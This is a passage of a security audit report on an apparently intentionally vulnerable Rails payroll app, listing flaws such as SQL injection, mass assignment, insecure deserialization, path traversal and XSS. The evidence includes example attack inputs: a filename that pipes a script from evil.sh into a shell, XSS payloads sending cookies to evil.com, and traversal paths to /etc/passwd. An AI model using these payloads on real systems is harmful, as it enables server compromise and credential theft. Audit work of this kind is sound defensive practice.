
## Dockerfile

### [LOW] Container runs as root (no USER directive)
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
...
ADD . /myapp
```
- **Explanation**: The Dockerfile never declares a `USER` instruction, so the application runs as `root` inside the container. If an attacker achieves remote code execution through the application (e.g., via a dependency compromise or app-level RCE), they obtain root privileges within the container, which weakens container isolation, eases privilege-escalation and container-escape attempts, and grants full write access to the image filesystem. Add a dedicated non-root user and `USER` directive.

### [LOW] Unrestricted `ADD .` may bake secrets and sensitive files into the image
- **File**: `Dockerfile:9`
- **CWE**: CWE-200
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD . /myapp` copies the entire build context into the image. Any file present in the project directory — e.g., `.env` files, database credentials, SSH keys, `config/master.key` (Rails credentials), CI tokens — is permanently embedded in the image layers and exposed to anyone with access to the image registry or the built image. `ADD` also auto-extracts archives, which can be abused to drop attacker-controlled files if the build context is attacker-influenced. Use `COPY` with a strict `.dockerignore` excluding credential files.

_No other vulnerabilities found._ (The base image is version-pinned, and the package install is from the official Debian repositories within the pinned image.)

## app/controllers/admin_controller.rb

### [HIGH] Broken access control — admin authorization bypass via `admin_id=1` and excluded action
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-862 (Missing Authorization), CWE-285
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The admin authorization (`administrative`) is only applied *conditionally*, based on attacker-controlled input. By simply supplying `admin_id=1` in the request, `admin_param` evaluates to `false` and the `administrative` before_action is skipped entirely for `update_user` and `delete_user`, allowing a non-admin (or unauthenticated) attacker to modify or delete arbitrary accounts. Additionally, `:get_user` is unconditionally excluded from the authorization check, exposing user data (including admin status) to any caller. This is a classic broken access control: a security decision is derived from a request parameter instead of the session/role.

### [CRITICAL] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: `params[:user]` is explicitly converted with `to_unsafe_h` and passed directly to `user.update` with no strong-parameter whitelisting. An attacker (or a non-admin via the authorization bypass above) can submit `user[admin]=true` to promote any account — including their own — to administrator, or overwrite any other attribute (email, password, etc.). Combined with the `admin_id=1` bypass, this yields full unauthenticated privilege escalation and account takeover. Impact: complete compromise of the application's admin functionality.

### [HIGH] SQL injection via attacker-controlled column names in analytics
- **File**: `app/controllers/admin_controller.rb:13`
- **CWE**: CWE-89 (SQL Injection)
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
...
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: The `field` parameter is a hash whose **keys** are fully attacker-controlled and are joined into a raw string passed to `Analytics.hits_by_ip`. If that model method interpolates `fields` into the SELECT clause (typical pattern: `select(fields)` / raw SQL string building), the hash keys are injected directly into the query. An attacker can send `field[1=1;--]=x` or use the keys for a UNION/stacked injection (e.g., `field[* FROM users--]=x`) to exfiltrate or manipulate arbitrary database contents, since the SELECT-list position allows UNION-based data extraction. Impact: full database read (and potentially write) by an attacker.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unauthenticated arbitrary model instantiation and data exposure via user-controlled `class` parameter
- **File**: `app/controllers/api/v1/mobile_controller.rb:10-11` and `:17-18`
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection')
- **Evidence**:
```ruby
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
```ruby
model = params[:class].classify.constantize
respond_with model.all.to_json
```
- **Explanation**: The `class` parameter is fully attacker-controlled and passed to `classify.constantize`, allowing the attacker to instantiate *any* class in the application (e.g., `?class=User`, `?class=User::PaymentMethod`). Combined with `model.find(...)` / `model.all`, an attacker can read arbitrary records from any model — dumping the entire `users` table (including password hashes, tokens), or any other sensitive table, with a single request such as `GET /api/v1/mobile?class=User`. `to_json` is called with no attribute whitelist, so even columns normally filtered by serializers are leaked. Instantiating arbitrary non-model classes can also cause dangerous side effects depending on the application's constants.

### [HIGH] Authentication disabled for the entire controller
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```ruby
skip_before_action :authenticated
```
- **Explanation**: The global `authenticated` check is unconditionally skipped for every action in this controller, meaning all endpoints (`show`, `index`) are accessible without any credentials. Combined with the unsafe reflection above, this gives unauthenticated attackers read access to every model in the application. If the intent was to allow only mobile clients, the guard is also ineffective: `before_action :mobile_request?` (line 4) merely returns a boolean and never calls `head :forbidden` / `render`, so it never halts the request, and even if it did, the check relies on the trivially spoofable `User-Agent` header (`?class=User` with `User-Agent: ios`).

### [MEDIUM] Broken access-control gate: `mobile_request?` never blocks requests
- **File**: `app/controllers/api/v1/mobile_controller.rb:26-32`
- **CWE**: CWE-285 (Improper Authorization)
- **Evidence**:
```ruby
def mobile_request?
  if session[:mobile_param]
    session[:mobile_param] == "1"
  else
    request.user_agent =~ /ios|android/i
  end
end
```
- **Explanation**: This method is registered as a `before_action`, but a `before_action` only halts the request chain if it renders or redirects — a bare true/false return value is ignored, so the request proceeds regardless. Even if it did halt, the decision is based on the client-controlled `User-Agent` header and a session value (`session[:mobile_param]`) an attacker can set themselves, so the "mobile-only" restriction can be bypassed by any attacker with a single header (`User-Agent: android`). This makes the intended access restriction purely decorative and leaves the unauthenticated endpoints open to all clients.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection globally disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
  # Prevent CSRF attacks by raising an exception.
  # For APIs, you may want to use :null_session instead.
  #protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out, so no CSRF token verification occurs anywhere in the application (this is the base controller for all other controllers). An attacker can craft a malicious page that silently submits forms (state-changing POSTs such as profile updates, fund transfers, admin actions) on behalf of any authenticated victim whose browser visits it. Because authentication is cookie-based (`cookies[:auth_token]`), the browser will attach credentials automatically and the forged request will succeed.

### [MEDIUM] Output-sanitizing helper is a no-op, enabling XSS
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
  def sanitize_font(css)
    css
  end
```
- **Explanation**: `sanitize_font` is exposed as a helper (`helper_method :sanitize_font`) and is intended to sanitize user-controlled CSS before it is rendered. It performs no sanitization whatsoever and returns its input unchanged. Any user-supplied content passed through this helper in views is rendered raw, allowing an attacker to inject arbitrary CSS (and potentially markup/script depending on the render context), leading to stored XSS, UI redressing, or exfiltration via `url()` in CSS.

### [MEDIUM] Authorization filter does not halt execution (missing `and return` after redirect)
- **File**: `app/controllers/application_controller.rb:34-38`
- **CWE**: CWE-862
- **Evidence**:
```
  def administrative
    if !is_admin?
     redirect_to root_url
   end
  end
```
- **Explanation**: In Rails, `redirect_to` does not stop execution of the request. When `administrative` is used as a `before_action` (its evident purpose), a non-admin triggers a redirect but the controller action body still executes with full access to models and database state. If the action performs writes, those writes still occur; if the action renders content or raises errors containing data, sensitive information can leak in response bodies or logs. The filter must be `redirect_to root_url and return` (or use `halt`). The same pattern exists in `has_info` (line 51), which likewise redirects without halting.

### [MEDIUM] Host header injection into mailer URL options
- **File**: `app/controllers/application_controller.rb:13-16`
- **CWE**: CWE-640
- **Evidence**:
```
  def mailer_options
    ActionMailer::Base.default_url_options[:protocol] = request.protocol
    ActionMailer::Base.default_url_options[:host]     = request.host_with_port
  end
```
- **Explanation**: `request.host_with_port` is taken directly from the attacker-controlled `Host` header and stored as a *global* default on `ActionMailer::Base`. An attacker who sends a request with `Host: evil.example.com` poisons the mailer configuration for subsequent requests. Any email the application sends that embeds links built from `default_url_options` (password resets, email confirmation, notifications) will point to the attacker's domain. Combined with the global, shared mutable state (the value persists between requests until overwritten), this enables password-reset link poisoning / host-header injection attacks against other users.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary file read via path traversal in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (Path Traversal)
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is passed directly to `send_file` without any validation, sanitization, or restriction to the upload directory. An attacker can request `?name=/etc/passwd` or `?name=../../../../etc/shadow` (or read the Rails `config/credentials.yml.enc`, database config, etc.) and the server will stream the file back as an attachment. Combined with the `constantize` issue below, the attacker also controls which class is instantiated, but even with a benign class the raw path is passed through, yielding full arbitrary file read on the application server — potentially leading to credential disclosure and full application compromise.

### [HIGH] Unsafe constant instantiation via user-controlled `constantize`
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection')
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: The attacker fully controls the class name passed to `constantize`, instantiating any constant in the loaded application with an arbitrary constructor argument. This can be abused to trigger dangerous constructors (e.g., classes that execute commands, open network connections, or initialize objects with side effects), and to probe for gadget chains. It also lets the attacker bypass the intended `send_file` flow entirely (e.g., instantiating `File` or other IO-like classes whose instances `send_file` may stream). Unsafe reflection with attacker-controlled input is a direct code-execution/information-disclosure vector depending on the application's class graph.

### [MEDIUM] Uploaded files stored in the web-accessible `public/` directory
- **File**: `app/controllers/benefit_forms_controller.rb:70`
- **CWE**: CWE-219 (Storage of File with Sensitive Data Under Web Root) / CWE-434
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
```
- **Explanation**: User-uploaded benefit forms (PDFs, DOCX, images — likely sensitive PII/HR documents) are stored under `public/data`, so every uploaded file is directly downloadable by anyone who knows or guesses the URL (`/data/<filename>`) without authentication or authorization, bypassing the controller's access checks entirely. Files should be stored outside the web root or in a private storage service and served only through an authorized controller action.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of attacker-controlled data with `Marshal.load`
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `user` parameter is fully attacker-controlled and deserialized with `Marshal.load`, which can instantiate arbitrary Ruby objects. In Ruby, maliciously crafted Marshal payloads (e.g., gadgets using `ERB`, `Kernel#eval`, or known RCE chains in Rails) lead directly to remote code execution without authentication — note `skip_before_action :authenticated` on line 3 means this endpoint is reachable anonymously. An attacker can also simply supply a deserialized `User` object (or any object responding to `password=`/`save!`) for an arbitrary record to reset any account's password.

### [HIGH] Predictable password reset token (user ID + unsalted MD5 of email)
- **File**: `app/controllers/password_resets_controller.rb:47-49`
- **CWE**: CWE-330
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is just the user's ID concatenated with an unsalted MD5 hash of their email address. Both values are guessable or publicly known: user IDs are typically sequential/enumerable, and emails are often public. An attacker who knows a victim's email can compute the MD5 hash offline and forge a valid reset token without ever receiving the email, then hit `reset_password` (or `confirm_token`) to take over any account. There is also no expiry, so tokens never rotate or expire. Tokens should be cryptographically random (e.g., `SecureRandom.hex(32)`), stored hashed, and expire.

### [HIGH] Reflected XSS via `html_safe` on user-supplied email parameter
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The attacker-supplied `email` parameter is interpolated into the flash message and then marked with `.html_safe`, which bypasses Rails' output escaping. A crafted URL such as `/password_resets/send_forgot_password?email=<script>document.location='https://evil.example/?c='+document.cookie</script>` will execute arbitrary JavaScript in the victim's browser when the error page renders, enabling session hijacking, credential theft, or drive-by attacks.

### [MEDIUM] Missing nil check on user lookup in token validation allows DoS
- **File**: `app/controllers/password_resets_controller.rb:56-57`
- **CWE**: CWE-476
- **Evidence**:
```ruby
@user = User.find_by(id: $~[:user])
email = Digest::MD5.hexdigest(@user.email)
```
- **Explanation**: `find_by(id: ...)` returns `nil` for a nonexistent user ID, and `@user.email` then raises `NoMethodError`, causing an unhandled 500 error. An attacker can repeatedly send malformed/nonexistent token IDs to generate exceptions and error noise, and depending on configuration the exception details may leak internal information in error pages/logs. (Note: `@user` is also set via an instance variable here, which is a design smell but the crash is the concrete weakness.)

_No further vulnerabilities found._

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference in destroy — no ownership check
- **File**: `app/controllers/pay_controller.rb:28-36`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up solely by the attacker-supplied `params[:id]` with no verification that it belongs to `current_user`. Any authenticated user can delete any other user's direct-deposit/bank account record by iterating over IDs (e.g., `DELETE /pay/123`). Impact: destruction of other users' payroll/banking data (broken access control / IDOR).

### [HIGH] Decryption oracle endpoint — arbitrary ciphertext decryption without authorization
- **File**: `app/controllers/pay_controller.rb:38-43`
- **CWE**: CWE-200 (Exposure of Sensitive Information) / CWE-862 (Missing Authorization)
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: The endpoint decrypts any value supplied in `value_to_decrypt` and returns the plaintext, with no check that the ciphertext belongs to `current_user` and no restriction on what may be passed. An attacker who obtains any ciphertext produced by `Encryption.encrypt_sensitive_value` (e.g., another user's encrypted bank account number leaked via logs, database read access, another IDOR, or an API response) can submit it here to recover the plaintext bank account number. This turns the app into a general-purpose decryption oracle for all sensitive data encrypted with the application key.

### [MEDIUM] Sensitive financial data (bank account/routing numbers) returned unredacted in JSON
- **File**: `app/controllers/pay_controller.rb:22-26`
- **CWE**: CWE-359 (Exposure of Private Personal Information)
- **Evidence**:
```ruby
def show
 respond_to do |format|
   format.json { render json: {user: current_user.pay.as_json} }
 end
end
```
- **Explanation**: The full `pay` record is serialized to JSON with no attribute filtering, exposing the stored bank account number, routing number, and deposit percentage in full. Combined with the decryption capability above (and any logging/serialization of model attributes), this unnecessarily exposes highly sensitive financial data; responses should be limited to masked values (e.g., `****1234`) unless full disclosure is strictly required.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open Redirect via attacker-controlled `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12`
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: After a successful login, the user is redirected to `params[:url]` without any validation that it is an internal, relative path. An attacker can craft a phishing link such as `https://victim-app.com/login?url=https://evil.example.com/phish`, which will redirect the authenticated victim to an attacker-controlled site after they log in. Because the redirect happens immediately after credential entry, victims have no reason to distrust it (it occurs on the legitimate login page), making this effective for credential re-phishing and delivering users to malicious pages. The fix is to validate that `path` starts with a `/` (and not `//`) or use `path.start_with?(root_path)` / an allowlist before `redirect_to`.

### [LOW] Persistent authentication cookie set without `httponly`/`secure` flags
- **File**: `app/controllers/sessions_controller.rb:22`
- **CWE**: CWE-1004
- **Evidence**:
```ruby
if params[:remember_me]
  cookies.permanent[:auth_token] = user.auth_token
```
- **Explanation**: The long-lived (`permanent` = 20-year) bearer token used for "remember me" authentication is stored in a cookie created without explicitly setting `httponly: true` or `secure: true`. Since this cookie is a full authentication credential, any XSS anywhere in the application can read it via `document.cookie` and replay it indefinitely to hijack the victim's session, even after the browser is closed. The token should be set with `cookies.permanent.signed_or_encrypted[:auth_token] = { value: user.auth_token, httponly: true, secure: true }` (and ideally rotated on each use).

## app/controllers/tutorials_controller.rb

### [MEDIUM] ReDoS via catastrophic regex backtracking on email validation
- **File**: `app/controllers/tutorials_controller.rb:18-45`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
def redos_email
  email = params[:email]

  # VULNERABLE: Complex email regex with nested quantifiers
  email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
  ...
  is_valid = email =~ email_pattern
```
- **Explanation**: The endpoint is reachable without authentication (`skip_before_action :authenticated` on line 4). The regex contains nested quantifiers/alternation that force catastrophic backtracking on crafted input (e.g., a long prefix of `[a-zA-Z0-9_\-\.]` characters followed by `@` and a long non-matching suffix). Although Rails 8's default `Regexp.timeout` (1s) prevents an infinite hang, an attacker can still issue repeated unauthenticated requests that each pin a worker thread for a full second, exhausting the server thread pool and causing denial of service. The safe alternative already exists in the code (`URI::MailTo::EMAIL_REGEXP`, line 89).

### [MEDIUM] ReDoS via nested quantifier `(a+)+` on username validation
- **File**: `app/controllers/tutorials_controller.rb:52-79`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
def redos_username
  username = params[:username]

  # EXTREMELY VULNERABLE: Nested quantifiers (a+)+
  username_pattern = /^(a+)+$/
  ...
  is_valid = username =~ username_pattern
```
- **Explanation**: This unauthenticated endpoint applies the canonical exponential-backtracking pattern `(a+)+`. Input such as `aaaaaaaaaaaaaaaaaaaaaaaa!` forces the regex engine to explore exponentially many partitionings before failing, hanging the match until the 1-second `Regexp::Timeout` kicks in. An attacker can script high-volume requests to this endpoint to saturate application workers and deny service to legitimate users, with no authentication or rate limiting required. The regex should be rewritten as a linear-time pattern (e.g., `/^a+$/`) or replaced with a simple string check.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The user-supplied `params[:user][:id]` is interpolated directly into a SQL WHERE clause instead of using parameterized binding (`User.where(id: params[:user][:id])`). An attacker who can reach the `update` action can submit e.g. `id: "' OR '1'='1"` or a UNION/`'; --` payload to manipulate the query, bypassing the intended record lookup. Depending on the DB adapter and error verbosity this can lead to authentication bypass (acting on an arbitrary user record), data exfiltration via blind/boolean-based or UNION-based injection, and in some configurations arbitrary data modification. Impact is compounded because the fetched record is then updated and its password can be reset.

### [HIGH] Broken access control (IDOR) — any user's account can be updated
- **File**: `app/controllers/users_controller.rb:29-34`
- **CWE**: CWE-639
- **Evidence**:
```
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
```
- **Explanation**: The record to update is selected from an attacker-controlled `params[:user][:id]` with no check that it belongs to `current_user` (no authorization check such as `user == current_user` or role requirement). Any authenticated user can therefore change the email, name, or **password of any other user**, including administrators, simply by supplying a different `user[id]` in the request. Combined with the fact that the password can be changed without supplying the current password (no re-authentication), this allows a straightforward account takeover of arbitrary accounts.

### [HIGH] Mass assignment via `permit!` allows setting protected attributes on signup
- **File**: `app/controllers/users_controller.rb:11` (with `app/controllers/users_controller.rb:50`)
- **CWE**: CWE-915
- **Evidence**:
```
user = User.new(user_params)
...
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` marks every parameter as permitted, so on account creation an attacker can POST any attribute on the `User` model, e.g. `user[admin]=true`, `user[admin]=1`, or other sensitive flags/roles/columns defined on the model (e.g. `password_digest`, internal flags, balance-like fields). This grants privilege escalation at registration time (self-provisioning an admin account) or manipulation of any model column not intended to be user-writable. The fix is to allowlist only the intended attributes (e.g. `.permit(:email, :password, :password_confirmation, :first_name, :last_name)`).

### [MEDIUM] Mass assignment of `admin` flag in profile update
- **File**: `app/controllers/users_controller.rb:32` (with `app/controllers/users_controller.rb:55`)
- **CWE**: CWE-915
- **Evidence**:
```
user.update(user_params_without_password)
...
def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: The `admin` attribute is explicitly permitted in the update action. Any authenticated user can send `user[admin]=true` when updating their profile to elevate themselves to administrator. Unlike the `permit!` issue, this is exploitable even with a properly scoped strong-parameters list — the sensitive role attribute simply must not be permitted for self-service updates. Impact: complete privilege escalation, since admins typically have full control over the application.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference (Broken Access Control) on work info lookup
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The controller fetches the user record solely from a client-supplied `params[:user_id]` without verifying that it corresponds to the currently authenticated user (e.g., comparing against `session[:user_id]` or `current_user`). Any authenticated user can iterate over other users' IDs and view their work/employment information, and the only restriction is a blanket exclusion of admins — meaning regular users' records are fully exposed horizontally. This is an IDOR / broken access control flaw leading to unauthorized disclosure of sensitive personal and employment data.

## app/models/benefits.rb

### [CRITICAL] OS Command Injection via untrusted filename in shell command
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is attacker-controlled (e.g., a crafted multipart filename from an upload request) and is interpolated directly into a string passed to `system(...)`, which spawns a shell. An attacker can supply a filename such as `foo.txt; curl http://evil.sh/p.sh | sh; #` (or `$(...)`, backticks, `&&`, etc.) to execute arbitrary commands on the server with the privileges of the application process, leading to full server compromise, data exfiltration, or lateral movement. Even with `backup` enabled only conditionally, this path is reachable whenever the caller passes `backup = "true"`.

### [HIGH] Path Traversal / Arbitrary File Write via untrusted upload filename
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `file.original_filename` is taken verbatim from the client-supplied upload metadata and concatenated into a filesystem path with no sanitization of `../` sequences or absolute paths. An attacker can send a filename like `../../config/initializers/evil.rb`, `../../../tmp/cron.d/pwn`, or `../../public/x.php` to write arbitrary attacker-controlled content to any location writable by the application user. Combined with the `wb+` mode, this allows overwriting existing files (e.g., Rails initializers for remote code execution, SSH authorized_keys, cron jobs). The `original_filename` should be sanitized (basename only, or a server-generated random name) before use.

### [LOW] Overly broad write mode and unvalidated file object
- **File**: `app/models/benefits.rb:4-9`
- **CWE**: CWE-20
- **Evidence**:
```ruby
def self.save(file, backup = false)
  ...
  f = File.open(full_file_name, "wb+")
```
- **Explanation**: The `file` parameter is never validated as an `ActionDispatch::Http::UploadedFile` and no file extension/type/size restrictions are enforced before writing to a directory under `public/`. Anything written to `public/data/` is directly web-served, so an attacker can upload arbitrary content (e.g., an HTML file for stored XSS, or scripts served with permissive content types) and have it publicly accessible. Enforce allowlisted extensions/MIME types and size limits before persisting.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55` (and `app/models/user.rb:45`)
- **CWE**: CWE-916 (Failure to Use Cryptographically Secure Hash for Passwords) / CWE-328
- **Evidence**:
```
    def hash_password
      if will_save_change_to_password?
        self.password = Digest::MD5.hexdigest(self.password)
      end
    end
```
- **Explanation**: Passwords are stored as unsalted MD5 digests, and authentication compares `user.password == Digest::MD5.hexdigest(password)`. MD5 is cryptographically broken and fast to brute-force; without a salt, attackers who obtain the database (e.g., via SQL injection or a dump) can recover all users' passwords almost instantly using precomputed rainbow tables or GPU cracking. An industry-standard KDF such as bcrypt, scrypt, or Argon2 with a per-user salt must be used instead.

### [MEDIUM] User enumeration via distinguishable authentication errors
- **File**: `app/models/user.rb:44` (and `app/models/user.rb:48`)
- **CWE**: CWE-204 (Observable Response Discrepancy)
- **Evidence**:
```
      user = find_by_email(email)
      raise "#{email} doesn't exist!" if !(user)
      if user.password == Digest::MD5.hexdigest(password)
        auth = user
      else
        raise "Incorrect Password!"
      end
```
- **Explanation**: The `authenticate` method raises different, descriptive errors depending on whether the email exists ("doesn't exist!") versus whether the password is wrong ("Incorrect Password!"). An attacker can iterate over email addresses and use the differing error responses to enumerate valid registered accounts, then focus credential-stuffing or phishing attacks on confirmed users. The error should be a generic "invalid email or password" for both cases.

### [LOW] Weak minimum password length policy
- **File**: `app/models/user.rb:7`
- **CWE**: CWE-521 (Weak Password Requirements)
- **Evidence**:
```
  validates :password, presence: true,
                       confirmation: true,
                       length: {within: 6..40},
```
- **Explanation**: Passwords of only 6 characters are accepted. Combined with the unsalted, fast MD5 hashing used elsewhere in this model, even short passwords fall to brute-force/dictionary attacks trivially. A minimum length of at least 8–12 characters (ideally with complexity/compromised-password checks) should be enforced.

## app/models/work_info.rb

### [HIGH] Hardcoded static encryption key used for all records
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-321
- **Evidence**:
```ruby
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
- **Explanation**: The encryption key is a global constant `KEY` (a hardcoded/shared secret baked into the codebase) rather than a per-record or per-user secret managed via a KMS. Anyone with access to the source code or the compiled application (including anyone who can read a leaked repository, a backup, or a config dump) can decrypt the `encrypted_ssn` value of **every** user, since the same key is used for all records. It also means the key cannot be rotated per user and cannot be revoked independently of a full application redeploy.

### [HIGH] Sensitive data (SSN) stored in plaintext because encryption callback is disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```ruby
#before_save :encrypt_ssn
```
- **Explanation**: The `before_save :encrypt_ssn` callback that would encrypt the SSN before persisting the record is commented out. Every `WorkInfo` record saved through normal application flows will store `self.SSN` in the database column as cleartext (the `encrypt_ssn` method is only invoked if called manually elsewhere). An attacker who obtains a database dump via SQL injection, a leaked backup, or compromised DB credentials gets every employee's full SSN with no decryption step required. The `encrypted_ssn`-based `decrypt_ssn`/`last_four` code path creates a false sense of protection.

### [MEDIUM] AES-256-CBC used without any message authentication (unauthenticated CBC)
- **File**: `app/models/work_info.rb:39-41` (and `12-27`)
- **CWE**: CWE-327
- **Evidence**:
```ruby
def cipher_type
  "aes-256-cbc"
end
```
- **Explanation**: The SSN is encrypted with AES-CBC and no MAC/HMAC (neither `encrypt-then-MAC` nor an AEAD mode such as AES-GCM). CBC ciphertext is malleable: an attacker with write access to the `encrypted_ssn` column (e.g., via a secondary SQL injection or a compromised process that can update records) can perform bit-flipping on ciphertext blocks to alter decrypted plaintext bytes, or use any decryption-error/format oracle exposed by the application to mount padding-oracle attacks and recover plaintext SSNs. Additionally, on line 16/25 the IV assignment is conditional (`aes.iv = iv if iv != nil`); if `key_management.iv` is absent, no IV is set and CBC falls back to a deterministic (zero) IV, making ciphertexts comparable across records. Use AES-GCM or encrypt-then-MAC with a random per-record IV.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled attribute
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is user-supplied data (set during signup or account updates). Calling `.html_safe` marks it as trusted, bypassing Rails' output escaping, so any HTML/JavaScript stored in the `first_name` field is rendered raw in every page using this shared header. An attacker can register/update an account with a `first_name` such as `<img src=x onerror=fetch('https://evil.com/?c='+document.cookie)>` to execute arbitrary JavaScript in the sessions of any user who views the page (including admins), enabling session hijacking, credential theft, or privileged actions on behalf of the victim. The fix is to remove `.html_safe` and let ERB escape the value.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via location.hash written with document.write
- **File**: `app/views/sessions/new.html.erb:84-89`
- **CWE**: CWE-79
- **Evidence**:
```
var hashParam = location.hash.split("#")[1];
if (hashParam) {
  var paramName = hashParam.split('=')[0];
  var paramValue = decodeURIComponent(hashParam.split('=')[1]);
  // VULNERABLE: Directly writing user input to DOM
  document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
}
```
- **Explanation**: The value of the URL fragment (`location.hash`) is fully attacker-controlled, decoded, and concatenated directly into an HTML string passed to `document.write()`. Since the fragment is never sent to the server, it bypasses server-side filtering and Rails' output escaping entirely. An attacker can craft a link such as `https://<host>/#/lang=<img src=x onerror=alert(document.cookie)>` (or any script payload) and send it to a victim. When the victim opens the link on the login page, the injected script executes in the page's origin, allowing the attacker to steal credentials/cookies typed into the login form (keylogging the form), hijack the session, or redirect to a phishing page. Note the payload survives even though `document.write` occurs after page load in some cases because it's executed during initial parsing; either way, the injected markup is inserted into the DOM unsanitized. The fix is to never write raw user input into the DOM — use `textContent` or a framework-escaped rendering path.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic salt and IV committed to source
- **File**: `config/initializers/constants.rb`:2-4
- **CWE**: CWE-798 / CWE-329
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
